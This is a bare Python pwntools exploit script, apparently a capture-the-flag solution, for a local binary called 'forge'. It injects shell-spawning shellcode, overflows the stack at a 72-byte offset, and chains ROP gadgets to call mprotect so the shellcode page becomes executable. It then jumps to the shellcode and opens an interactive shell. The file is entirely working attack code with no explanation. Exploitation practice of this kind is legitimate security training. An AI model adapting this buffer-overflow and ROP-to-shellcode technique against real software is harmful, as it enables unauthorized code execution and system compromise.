#!/usr/bin/env python3 
from pwn import *
context.binary=elf=ELF("./forge",checksec=False)

p = process(elf.path)

offset_rip = 72

shell = asm(shellcraft.sh())

shellcode = elf.sym.shellcode 
page = shellcode &~0xfff

p.recvuntil(b"[forge] Send shellcode:")

p.send(shell.ljust(0x400,b"\x00"))
p.recvuntil(b"[forge] Input:")

payload = flat(
    b"A" * offset_rip,
    p64(elf.sym.pop_rdi_ret),p64(page),
    p64(elf.sym.pop_rsi_ret),p64(0x1000),
    p64(elf.sym.pop_rdx_ret),p64(7),
    p64(elf.plt.mprotect),
    p64(shellcode)
)

p.send(payload)
p.interactive()